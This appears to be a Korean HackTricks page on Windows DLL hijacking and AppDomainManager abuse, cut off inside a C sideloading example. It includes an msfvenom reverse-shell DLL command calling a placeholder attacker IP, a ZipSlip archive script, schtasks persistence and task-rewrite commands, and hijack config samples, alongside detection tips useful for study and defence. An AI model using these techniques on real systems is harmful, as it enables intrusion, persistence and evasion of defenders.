# <span class="translation-source-anchor" id="dll-hijacking"></span>DLL 하이재킹

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>기본 정보

DLL 하이재킹은 신뢰할 수 있는 애플리케이션이 악성 DLL을 로드하도록 조작하는 기법입니다. 이 용어에는 **DLL 스푸핑, 인젝션, 사이드로딩**과 같은 여러 전술이 포함됩니다. 주로 코드 실행 및 지속성 확보에 사용되며, 권한 상승에는 비교적 덜 사용됩니다. 여기서는 권한 상승에 초점을 맞추지만, 하이재킹 방식은 목표가 달라도 동일합니다.

### <span class="translation-source-anchor" id="common-techniques"></span>일반적인 기법

DLL 하이재킹에는 여러 방법이 사용되며, 각 방법의 효과는 애플리케이션의 DLL 로드 방식에 따라 달라집니다.<sup>[[4]](#references)</sup>

1. **DLL 교체**: 정품 DLL을 악성 DLL로 바꾸는 방법으로, DLL 프록시를 사용해 원본 DLL의 기능을 유지할 수도 있습니다.
2. **DLL 검색 순서 하이재킹**: 애플리케이션의 검색 패턴을 악용해 악성 DLL을 정품 DLL보다 앞선 검색 경로에 배치합니다.
3. **팬텀 DLL 하이재킹**: 존재하지 않는 필수 DLL이라고 애플리케이션이 착각하도록 악성 DLL을 만들어 로드하게 합니다.
4. **DLL 리디렉션**: `%PATH%` 또는 `.exe.manifest` / `.exe.local` 파일과 같은 검색 매개변수를 수정해 애플리케이션이 악성 DLL을 가리키도록 합니다.
5. **WinSxS DLL 교체**: WinSxS 디렉터리의 정품 DLL을 악성 DLL로 대체하는 방법으로, 흔히 DLL 사이드로딩과 관련됩니다.
6. **상대 경로 DLL 하이재킹**: 복사한 애플리케이션과 함께 악성 DLL을 사용자가 제어할 수 있는 디렉터리에 배치합니다. 바이너리 프록시 실행 기법과 유사합니다.

애플리케이션은 **자체 DLL 로더**를 구현할 수도 있습니다. 권한이 있는 프로세스가 `Libraries` 또는 `Plugins`와 같은 하위 디렉터리를 열거한 다음 선택한 DLL을 헬퍼에 전달할 수 있으며, 이 과정은 일반적인 Windows DLL 검색 순서와 무관하게 이루어집니다. 다른 계정이 해당 디렉터리에 파일을 만들 수 있다면, 이를 검토해야 할 단서로 보십시오. 프로세스 ID, 디렉터리에 실제 적용되는 ACL, 파일 선택 규칙, 그리고 실제로 도달 가능한 로드 작업을 확인해야 합니다. 실행 파일 옆의 디렉터리에 쓰기 권한이 있다는 사실만으로 프로세스가 해당 디렉터리에서 DLL을 로드한다고 단정할 수는 없습니다.

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>설치 후 PE 가져오기 테이블 변조

일반적인 사이드로딩은 신뢰할 수 있는 PE를 변경하지 않은 채 DLL 이름 확인 과정에서 우선권을 차지합니다. 반면 **가져오기 테이블 변조**는 신뢰할 수 있는 프로그램이 이미 로드한 PE를 수정합니다. 공격자는 공격자가 제어하는 DLL에 대한 가져오기 디스크립터와 관련 조회 테이블/IAT 항목을 추가합니다. Windows가 해당 종속성을 재귀적으로 확인하면 추가된 DLL을 매핑하고, 겉보기에는 합법적인 프로세스 내부에서 초기화 코드를 실행합니다. 이는 디스크상의 PE를 수정하는 것으로, 실행 중인 IAT 함수 포인터를 런타임 후크로 교체하는 작업과는 다릅니다.<sup>[[31]](#references)[[32]](#references)</sup>

수정 대상 PE는 사용자가 실행하거나 작업 스케줄러가 시작하는 실행 파일이 아니라 중간 단계의 공급업체 DLL일 수 있습니다. 재사용 가능한 공격 체인은 다음과 같습니다.<sup>[[32]](#references)</sup>

1. 정품 실행 파일과 종속 파일을 공격자가 제어하는 디렉터리에 복사합니다.
2. 종속성 하나의 가져오기 구조를 패치해 악성 DLL을 참조하도록 하면서도, 해당 종속성이 기대하는 내보내기와 정상 동작은 유지합니다.
3. 자동 실행 항목이나 예약 작업을 구성해 정상 실행 파일을 시작합니다. 로더는 변경된 종속성을 매핑한 다음 새로 가져온 DLL을 매핑합니다. 작업 열거 방법은 [Autoruns를 이용한 권한 상승](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks)을 참조하세요.
4. 비용이 큰 작업은 `DllMain`에서 수행하지 마세요. 관찰된 로더는 작업자 스레드를 만들고 그곳에서 단계별 복호화를 계속했습니다.

공급업체 패키지는 깨끗하고 가져오기 수정은 설치 후에 이뤄지는 경우, 이는 공급업체 측 공급망 침해와 다릅니다. 호스트 EXE뿐 아니라 스테이징된 디렉터리의 모든 모듈을 분류하세요. 종속성 가져오기 목록과 해시를 정상 설치본과 비교하고, 서명을 확인하며, `C:\ProgramData`처럼 예상치 못한 쓰기 가능한 위치에서 실행되는 공급업체 바이너리를 조사하세요. 그런 디렉터리에 복사된 크래시 보고 도구나 업데이터를 가리키는 예약 작업은 특히 유용한 조사 단서입니다.<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>AppDomainManager 하이재킹(`<exe>.config` + 공격자 어셈블리)

신뢰할 수 있는 **.NET Framework** 프로세스가 공격자 코드를 로드하게 하는 방법은 고전적인 DLL 사이드로딩만 있는 것이 아닙니다. 대상 실행 파일이 **관리형** 애플리케이션인 경우, CLR은 실행 파일 이름을 딴 **애플리케이션 구성 파일**도 확인합니다(예: `Setup.exe.config`). 이 파일은 사용자 지정 **AppDomainManager**를 정의할 수 있습니다. 구성 파일이 EXE 옆에 배치된 공격자 제어 어셈블리를 가리키면, CLR은 **애플리케이션의 정상 코드 경로보다 먼저** 해당 어셈블리를 로드하고 신뢰된 프로세스 내에서 실행합니다.<sup>[[24]](#references)</sup>

Microsoft의 .NET Framework 구성 스키마에 따르면 사용자 지정 관리자를 사용하려면 `<appDomainManagerAssembly>`와 `<appDomainManagerType>`가 모두 있어야 합니다.<sup>[[16]](#references)[[17]](#references)</sup>

최소 구성:

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

최소 관리자:

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

실무 참고 사항:
- 이 기법은 **.NET Framework에 한정**됩니다. Win32 DLL 검색 순서가 아니라 CLR 구성 구문 분석에 의존합니다.
- 호스트는 실제로 **관리형 EXE**여야 합니다. 빠른 분류에는 `sigcheck -m target.exe`, `corflags target.exe`를 사용하거나 PE 메타데이터에서 **CLR 런타임 헤더**를 확인하세요.
- 구성 파일 이름은 실행 파일 이름과 정확히 일치해야 하며(`<binary>.config`), 일반적으로 **EXE 옆에** 있습니다.
- 이 기법은 **Microsoft/공급업체의 서명된 바이너리**에 유용합니다. 신뢰된 EXE는 그대로 두고 악성 관리형 어셈블리를 프로세스 내에서 실행할 수 있기 때문입니다.
- 이미 쓰기 가능한 설치 프로그램/업데이트 디렉터리가 있다면 AppDomainManager 하이재킹을 **첫 번째 단계**로 사용한 뒤, 후속 단계에서 고전적인 DLL 사이드로딩이나 리플렉티브 로딩을 사용할 수 있습니다.

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>구성 파일 가젯으로 사용하는 서명된 AppDomainManager 형식

위에서 설명한 일반적인 AppDomainManager 구성 하이재킹은 공격자 어셈블리를 가리킵니다. 다른 .NET Framework 경로에서는 호스트와 함께 배치되거나 다른 방식으로 확인 가능한 **서명된 어셈블리**를 사용하며, 이 어셈블리의 관리자 형식은 공격자가 제어하는 보조 데이터를 읽습니다. 공격자는 여전히 관리형 호스트에 인접한 `.exe.config`와 보조 파일을 제어해야 합니다. 선택한 어셈블리에 서명이 있다고 해서 구성 입력이 안전해지는 것은 아닙니다. 구성 메커니즘은 확립된 AppDomainManager 동작이며, 아래의 서명된 형식 연쇄는 NetamLoader 분석에서 관찰되었습니다.<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

해당 체인에서 구성은 `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration`을 `Microsoft.HostIntegration.Connectors`에서 선택합니다. 초기화 과정에서 애플리케이션 디렉터리의 `fabric.config`을 찾습니다. `customType` 항목은 `System.Resources.ResXResourceSet`을 지정하고 생성자 인수로 `Resources.resx`를 전달하여, 공격자가 만든 관리자 DLL을 포함하지 않고도 리소스 파서에 도달합니다. 이를 위해서는 AppFabric 관련 서명된 어셈블리와 지정된 프레임워크 클래스가 대상에서 확인되어야 합니다. 이는 모든 관리형 EXE에 보편적으로 적용되는 특성이 아닙니다.<sup>[[35]](#references)</sup> 구성된 AppDomainManager를 사용하려면 애플리케이션에 완전 신뢰 권한도 필요합니다. 그렇지 않으면 CLR에서 `TypeLoadException`을 발생시킵니다.<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

`Resources.resx` 콘텐츠는 단순한 데이터 파일이 아니라 역직렬화 싱크입니다. 자세한 내용은 [RESX에서 BinaryFormatter 및 XAML로](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml)를 참조하세요. 보고된 단계에서 XAML 로더는 **소문자로 변환한 전체 호스트 명령줄**의 SHA-256 해시에서 AES 키도 도출하고, 디코딩된 블롭의 처음 16바이트를 IV로 사용했습니다. 따라서 다른 명령줄로 파일을 다시 실행하면 다음 XAML이 로드되기 전에 복호화에 실패합니다.<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>다운로더 및 예약 작업 부트스트랩으로서의 AppDomainManager

실제 침입에서 자주 쓰이는 패턴은 신뢰할 수 있는 관리형 EXE를 악성 `*.config` 파일 및 **소형 부트스트래퍼** 역할만 하는 악성 AppDomainManager DLL과 함께 사용하는 것입니다.<sup>[[25]](#references)</sup>

1. 사용자가 `%USERPROFILE%\Downloads`와 같이 그럴듯한 위치에서 서명된 .NET 설치 프로그램이나 업데이트 프로그램을 실행합니다.
2. 인접한 구성 파일로 인해 정식 앱 로직이 시작되기 **전에** CLR이 공격자 어셈블리를 로드합니다.
3. 악성 관리자는 **경로 확인**을 수행합니다(예를 들어, 호스트 EXE가 `Downloads`에서 실행 중일 때만 계속 진행하고, 두 번째 단계는 `%LOCALAPPDATA%`에서 실행될 때만 허용합니다).
4. 검사를 통과하면 페이로드를 `%LOCALAPPDATA%\PerfWatson2.exe`와 같은 사용자가 쓸 수 있는 경로에 다운로드하고 예약 작업으로 지속성을 설정합니다.

이 변형이 중요한 이유:
- 서명된 호스트 EXE는 변경되지 않으므로 기본 바이너리의 해시만 확인하는 초기 분석에서는 침해를 놓칠 수 있습니다.
- 단순한 **경로 기반 분석 방지** 기법은 흔합니다. ZIP/EXE/DLL 3종 파일을 데스크톱, 임시 폴더 또는 샌드박스 경로로 옮기면 체인이 의도적으로 끊길 수 있습니다.
- 첫 단계의 AppDomainManager DLL은 크기를 작게 유지해 흔적을 최소화하고, 실제 임플란트는 나중에 가져올 수 있습니다.

이 패턴에서 자주 보이는 최소한의 지속성 예:

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

Notes:
- ` /rl highest`는 해당 사용자/세션에 **사용 가능한 최고 수준**을 뜻하며, 그 자체로 SYSTEM 권한 상승을 보장하지는 않습니다.
- 운영자가 두 기법을 함께 연결하는 경우가 많더라도, 이 기법은 전통적인 누락 DLL 검색 순서 하이재킹보다는 **.NET 구성 악용을 통한 실행/지속성**으로 분류하는 편이 더 적절한 경우가 많습니다.

탐지 단서:
- **ZIP 압축 해제 경로**, `Downloads`, `%TEMP%` 또는 기타 사용자가 쓸 수 있는 폴더에서 실행되는 서명된 .NET 실행 파일과 같은 위치에 놓인 **파일** `<exe>.config`.
- 동작이 `%LOCALAPPDATA%`, `%APPDATA%` 또는 `Downloads`를 가리키고 이름이 브라우저/공급업체 업데이트 프로그램을 모방하는 새 예약 작업.
- 잠깐 실행된 뒤 다른 EXE를 즉시 다운로드하고 `schtasks.exe`를 생성하는 관리형 부트스트랩 프로세스.
- 실행 파일 경로가 예상된 사용자 프로필 디렉터리와 일치하지 않으면 일찍 종료되는 샘플.

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>기존 예약 작업을 하이재킹해 사이드로딩 체인을 다시 실행

지속성을 찾을 때 **새 작업 만들기**만 살펴보지 마세요. 일부 침입 세트는 합법적인 설치 프로그램이 **일반 업데이트 작업**을 만든 후, 기존 이름과 작성자, 트리거가 방어자에게 익숙하게 보이도록 **작업 동작을 다시 작성**할 때까지 기다립니다.

재사용 가능한 워크플로:
1. 합법적인 소프트웨어를 설치/실행하고 해당 소프트웨어가 일반적으로 만드는 작업을 확인합니다.
2. 작업 XML을 내보내고 현재 `<Exec><Command>` / `<Arguments>` 값을 기록합니다.<sup>[[23]](#references)</sup>
3. 동작만 바꿔 작업이 사용자 쓰기 가능 스테이징 디렉터리에서 **신뢰할 수 있는 호스트 EXE**를 시작하게 합니다. 그러면 해당 EXE가 실제 페이로드를 사이드로드하거나 AppDomain에 로드합니다.
4. 눈에 띄는 새 지속성 아티팩트를 만들지 말고 같은 작업 이름을 다시 등록합니다.

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

더 은밀한 이유:
- 작업 이름은 여전히 합법적으로 보일 수 있습니다(예: 공급업체 업데이트 프로그램).
- **작업 스케줄러 서비스**가 작업을 시작하므로, 부모/조상 프로세스 검증에서 `explorer.exe` 대신 예상된 스케줄링 체인이 확인되는 경우가 많습니다.
- **새 작업 이름**만 찾는 DFIR 팀은 등록은 이미 되어 있었지만 동작이 이제 `%LOCALAPPDATA%`, `%APPDATA%` 또는 공격자가 제어하는 다른 경로를 가리키는 작업을 놓칠 수 있습니다.

빠른 헌팅 점검 지점:
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- `C:\Windows\System32\Tasks\*` XML과 `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*` 메타데이터를 기준선과 비교합니다.
- **공급업체 업데이트 프로그램처럼 보이는 작업**이 **사용자 쓰기 가능 디렉터리**에서 실행되거나 같은 위치에 있는 `*.config` 파일과 함께 .NET EXE를 시작하면 경고를 생성합니다.

> [!TIP]
> HTML 스테이징, AES-CTR 구성, .NET 임플란트를 DLL 사이드로딩에 덧붙이는 단계별 체인은 아래 워크플로를 참조하세요.

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>사이드로드된 스테이지를 서비스 명령줄에 결합하기

사이드로드된 DLL은 예상된 호스트 EXE와 DLL 이름만으로는 충분하지 않을 수 있습니다. Mandiant는 명령줄 인수와 호스트 실행 파일 이름에 페이로드 복호화를 결합하는 로더를 설명했습니다.<sup>[[33]](#references)</sup> 나중에 서비스 기반 체인에서는 복사된 합법적인 호스트가 인접한 `mscoree.dll`을 로드했습니다. 이 DLL은 `LockClrVersion`를 내보냈으며, 서비스 인수와 호스트 실행 파일의 기본 이름으로 AES-128 키를 도출한 뒤에만 내장 스테이지를 복호화했습니다. 각 입력은 16바이트로 잘리거나 NUL 바이트로 패딩되었습니다. 바이트 단위 키는 `argument XOR embedded_key XOR executable_basename`이었으며, 이후 페이로드를 패딩 없이 AES-CBC로 복호화했습니다. 호스트 이름을 바꾸거나 예상된 인수 없이 실행하면 키가 달라져 DLL이 여전히 로드되더라도 이 스테이지는 복호화되지 않습니다. 이 변형을 재현하거나 분석할 때는 명령줄 인수와 기본 이름을 정확히 유지하세요.<sup>[[34]](#references)</sup>

이는 새로운 DLL 검색 순서 규칙이나 그 자체로 권한 상승 기능이 아니라, **일반적인 DLL 사이드로딩에 추가된 페이로드 게이트**입니다. 결과 권한 수준은 서비스의 보안 컨텍스트에 따라 결정됩니다. [GitHub 이슈/파일 C2 워크플로](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md)에서는 이후 전송 방식을 별도로 설명합니다.<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>누락된 DLL 찾기

시스템에서 누락된 DLL을 찾는 가장 일반적인 방법은 Sysinternals의 [procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon)을 실행하고, **다음** **필터 2개를 설정하는 것**입니다:

![일반적인 기법 - 누락된 DLL 찾기: 시스템에서 누락된 DLL을 찾는 가장 일반적인 방법은 Sysinternals의 procmon을 실행하고 다음 필터 2개를 설정하는 것입니다](<../../../images/image (961).png>)

![일반적인 기법 - 누락된 DLL 찾기: 시스템에서 누락된 DLL을 찾는 가장 일반적인 방법은 Sysinternals의 procmon을 실행하고 다음 필터 2개를 설정하는 것입니다](<../../../images/image (230).png>)

그런 다음 **파일 시스템 활동**만 표시합니다:

![일반적인 기법 - 누락된 DLL 찾기: 그런 다음 파일 시스템 활동만 표시합니다](<../../../images/image (153).png>)

**일반적인 누락 DLL**을 찾는 중이라면, 이 상태로 몇 **초** 동안 **계속 실행해 두세요** .\
**특정 실행 파일에서 누락된 DLL**을 찾으려면 **"프로세스 이름" "포함" `<exec name>`** 과 같은 필터를 추가로 설정한 다음, 해당 프로그램을 실행하고 이벤트 캡처를 중지하세요.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>누락된 DLL 악용하기

권한을 상승시키려면 권한이 높은 프로세스가 쓰기 가능한 위치에서 로드를 시도하는 **DLL을 찾으세요** . 정식 DLL이 있는 디렉터리보다 먼저 검색되는 디렉터리를 제어하는 경우나, 요청된 DLL이 존재하지 않고 검색 대상 디렉터리 중 하나에 쓸 수 있는 경우에 이런 상황이 발생할 수 있습니다.

### <span class="translation-source-anchor" id="dll-search-order"></span>DLL 검색 순서

**Microsoft 문서** [**에서**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **DLL이 구체적으로 어떻게 로드되는지 확인할 수 있습니다.**

**Windows 애플리케이션**은 정해진 순서에 따라 **미리 정의된 검색 경로**를 사용해 DLL을 찾습니다. 유해한 DLL을 이러한 디렉터리 중 하나에 전략적으로 배치해 정품 DLL보다 먼저 로드되도록 하면 DLL 하이재킹 문제가 발생합니다. 이를 방지하려면 애플리케이션이 필요한 DLL을 참조할 때 절대 경로를 사용하도록 해야 합니다.

아래에서 **32비트 시스템의 DLL 검색 순서**를 확인할 수 있습니다:

1. 애플리케이션을 로드한 디렉터리.
2. 시스템 디렉터리. [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya) 함수를 사용하면 이 디렉터리의 경로를 가져올 수 있습니다.(_C:\Windows\System32_)
3. 16비트 시스템 디렉터리. 이 디렉터리의 경로를 가져오는 함수는 없지만, 검색 대상에 포함됩니다. (_C:\Windows\System_)
4. Windows 디렉터리. [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya) 함수를 사용하면 이 디렉터리의 경로를 가져올 수 있습니다.
   1. (_C:\Windows_)
5. 현재 디렉터리.
6. PATH 환경 변수에 나열된 디렉터리입니다. 여기에는 **App Paths** 레지스트리 키에 지정된 애플리케이션별 경로가 포함되지 않습니다. DLL 검색 경로를 계산할 때는 **App Paths** 키를 사용하지 않습니다.

이는 **SafeDllSearchMode**가 활성화된 **기본** 검색 순서입니다. 비활성화하면 현재 디렉터리가 두 번째 순서로 올라갑니다. 이 기능을 비활성화하려면 **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** 레지스트리 값을 만들고 0으로 설정합니다(기본값은 활성화).

[**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa) 함수를 **LOAD_WITH_ALTERED_SEARCH_PATH**와 함께 호출하면 **LoadLibraryEx**가 로드하는 실행 모듈이 있는 디렉터리에서 검색을 시작합니다.

마지막으로 DLL은 이름 대신 절대 경로를 사용해 로드할 수 있습니다. 이 경우 Windows는 DLL 자체를 해당 경로에서만 찾습니다. 이름으로 요청된 종속 항목은 여전히 해당 검색 순서를 따릅니다.

검색 순서를 바꾸는 다른 방법도 있지만 여기서는 설명하지 않겠습니다.

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>임의 파일 쓰기를 미존재 DLL 하이재킹으로 연결하기

**관련 기법:** [권한이 있는 복구 작업을 대상으로 한 oplock 게이트 방식의 마운트 지점 전환](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation).

1. **ProcMon** 필터(`Process Name` = 대상 EXE, `Path`가 `.dll`로 끝남, `Result` = `NAME NOT FOUND`)를 사용해 프로세스가 찾으려 하지만 발견하지 못하는 DLL 이름을 수집합니다.<sup>[[14]](#references)</sup>
2. 바이너리가 **예약 작업/서비스**로 실행된다면, 해당 이름 중 하나를 가진 DLL을 **애플리케이션 디렉터리** (검색 순서 1번)에 넣으면 다음 실행 때 로드됩니다. 한 .NET 스캐너 사례에서 프로세스는 실제 사본을 `C:\Program Files\dotnet\fxr\...`에서 로드하기 전에 `C:\samples\app\`에서 `hostfxr.dll`을 찾았습니다.
3. 임의의 내보내기 항목을 포함한 페이로드 DLL(예: 리버스 셸)을 빌드합니다: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`.
4. 기본 공격 수단이 **ZipSlip 방식의 임의 쓰기**라면, 압축 해제 디렉터리 바깥으로 항목이 빠져나가 DLL이 앱 폴더에 저장되는 ZIP을 만듭니다:

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. 감시 중인 받은 편지함/공유 폴더에 아카이브를 전달합니다. 예약 작업이 프로세스를 다시 실행하면 악성 DLL을 로드하고 서비스 계정 권한으로 코드를 실행합니다.

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>구성에 따라 DLL 사이드로딩 디렉터리에 파일 배치

원격으로 가져오는 **에셋 구성**은 실행 파일 업데이트 매니페스트뿐 아니라 클라이언트가 다운로드한 파일을 저장할 위치도 결정할 수 있습니다. 영향을 받는 Windows용 Sogou 입력기 16.10 이전 버전에서는 `SGTool.exe --appid=scdreg -update`가 HTTP를 통해 브랜드 사전 아이콘 구성을 가져왔습니다. 응답은 `SGTool.exe`에 내장된 키와 IV를 사용하는 AES-256-CBC로 암호화되었으므로, 암호화만으로는 서버를 인증하지 못했습니다. DNS 확인이나 HTTP 응답을 제어하는 공격자는 대체 암호화 구성을 제공할 수 있었습니다. 다운로드 URL, 일치하는 `md5` 값, `icon` 대상 필드를 함께 변경할 수 있었습니다. 체크섬은 파일이 공급업체에서 온 것인지가 아니라 공격자가 선택한 파일인지 확인했습니다.<sup>[[36]](#references)</sup>

**구성 필드 → 저장된 파일 → 실행 트리거**의 흐름을 추적합니다. 이 사례에서는 위조된 아이콘 항목을 통해 서명된 실행 파일은 `\SogouInput\Components\SogouComMgr.exe`로, DLL은 `\SogouInput\Components\libcef.dll`로 저장되었습니다. 나중에 구성 요소가 설치되거나 로드될 때 대체된 관리자가 실행되며, 인접한 DLL을 로드합니다. 또는 정당한 관리자가 `-invoke BizCenterComBundle BizCenterCom`을 처리할 때 버전이 지정된 `\Components\biz_center\<version_number>\` 디렉터리에서 준비된 도우미 실행 파일을 실행할 수 있습니다. 그러면 도우미가 인접한 DLL을 사이드로드합니다. 두 경로는 동시에 사용할 수 없습니다. 첫 번째 경로가 두 번째 경로에 필요한 관리자를 대체하기 때문입니다. 두 방법 모두 애플리케이션에 문제를 일으킬 수 있으며, 새 구성 요소 버전은 준비된 버전별 디렉터리를 우회할 수 있습니다. 실행은 구성 요소의 컨텍스트에서 이루어지며, 본질적으로 상승된 권한으로 실행되는 것은 아닙니다. 인증되지 않은 관련 메타데이터/체크섬 경계에 대해서는 [자동 업데이트 프로그램 하이재킹](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system)을 참조하세요.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>RTL_USER_PROCESS_PARAMETERS.DllPath를 통한 사이드로딩 강제

새로 생성되는 프로세스의 DLL 검색 경로에 결정적으로 영향을 주는 고급 방법은 ntdll의 네이티브 API로 프로세스를 생성할 때 RTL_USER_PROCESS_PARAMETERS의 DllPath 필드를 설정하는 것입니다. 여기에 공격자가 제어하는 디렉터리를 지정하면, 이름으로 가져온 DLL을 확인하는 대상 프로세스(절대 경로를 사용하지 않고 안전한 로드 플래그도 사용하지 않는 경우)가 해당 디렉터리에서 악성 DLL을 로드하도록 만들 수 있습니다.

핵심 아이디어
- RtlCreateProcessParametersEx로 프로세스 매개변수를 만들고, 사용자가 제어하는 폴더(예: 드로퍼/언패커가 있는 디렉터리)를 가리키는 사용자 지정 DllPath를 지정합니다.
- RtlCreateUserProcess로 프로세스를 생성합니다. 대상 바이너리가 이름으로 DLL을 확인할 때 로더는 확인 과정에서 지정된 DllPath를 참조하므로, 악성 DLL이 대상 EXE와 같은 디렉터리에 없어도 안정적으로 사이드로딩할 수 있습니다.

Notes/limitations
- 이 설정은 생성 중인 자식 프로세스에 영향을 줍니다. 현재 프로세스에만 영향을 주는 SetDllDirectory와는 다릅니다.
- 대상은 이름으로 DLL을 가져오거나 LoadLibrary를 호출해야 합니다(절대 경로를 사용하지 않으며 LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories도 사용하지 않아야 함).
- KnownDLLs와 하드코딩된 절대 경로는 하이재킹할 수 없습니다. 전달된 내보내기와 SxS가 우선순위를 바꿀 수 있습니다.

최소 C 예제(ntdll, 와이드 문자열, 단순화된 오류 처리):

<details>
<summary>전체 C 예제: RTL_USER_PROCESS_PARAMETERS.DllPath를 통한 DLL 사이드로딩 강제</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
